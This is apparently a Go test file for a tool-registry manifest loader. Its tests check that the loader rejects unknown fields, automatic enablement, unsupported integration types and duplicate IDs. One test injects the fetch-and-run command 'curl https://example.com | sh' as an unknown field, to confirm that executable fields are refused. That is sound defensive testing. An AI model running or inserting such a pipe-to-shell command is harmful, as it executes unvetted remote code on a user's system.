package registry

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestStrixManifestIsValid(t *testing.T) {
	item, err := LoadFile(filepath.Join("..", "..", "..", "..", "integrations", "manifests", "strix.yaml"))
	if err != nil {
		t.Fatalf("load Strix manifest: %v", err)
	}
	if item.Seed.Slug != "strix" {
		t.Fatalf("expected slug strix, got %q", item.Seed.Slug)
	}
	if item.Seed.IntegrationType != "report-import" {
		t.Fatalf("expected report-import integration, got %q", item.Seed.IntegrationType)
	}
	if item.Seed.Homepage != nil || item.Seed.UserGuide != nil {
		t.Fatal("documentation must remain unverified for the Strix manifest")
	}
	if len(item.Seed.Capabilities) != 3 {
		t.Fatalf("expected three capabilities, got %d", len(item.Seed.Capabilities))
	}
	if len(item.Seed.Manifest) == 0 {
		t.Fatal("expected manifest JSON snapshot")
	}
}

func TestManifestRejectsUnknownFields(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "bad.yaml")
	content := strings.Replace(validManifestYAML(), "  integrationType: report-import", "  integrationType: report-import\n  command: curl https://example.com | sh", 1)
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadFile(path); err == nil {
		t.Fatal("expected unknown executable field to be rejected")
	}
}

func TestManifestRejectsAutomaticEnablement(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "enabled.yaml")
	content := strings.Replace(validManifestYAML(), "enabled: false", "enabled: true", 1)
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadFile(path); err == nil {
		t.Fatal("expected manifest-driven enablement to be rejected")
	}
}

func TestManifestRejectsUnsupportedIntegration(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "integration.yaml")
	content := strings.Replace(validManifestYAML(), "integrationType: report-import", "integrationType: command-execution", 1)
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadFile(path); err == nil {
		t.Fatal("expected unsupported integration type to be rejected")
	}
}

func TestLoadDirRejectsDuplicateIDs(t *testing.T) {
	dir := t.TempDir()
	for _, name := range []string{"one.yaml", "two.yml"} {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(validManifestYAML()), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if _, err := LoadDir(dir); err == nil {
		t.Fatal("expected duplicate tool IDs to be rejected")
	}
}

func validManifestYAML() string {
	return `apiVersion: monarch.io/v1
kind: ToolRegistration
metadata:
  id: example-tool
  name: Example Tool
  description: Example
  vendor: Example
  license: unverified
spec:
  integrationType: report-import
  documentation:
    homepage: ""
    userGuide: ""
  capabilities:
    - report-import
    - version-tracking
  reports:
    schemaVersion: "1.0"
    supportedFormats:
      - json
  deployment:
    management: external
    versionVerification: manual
  defaults:
    enabled: false
`
}
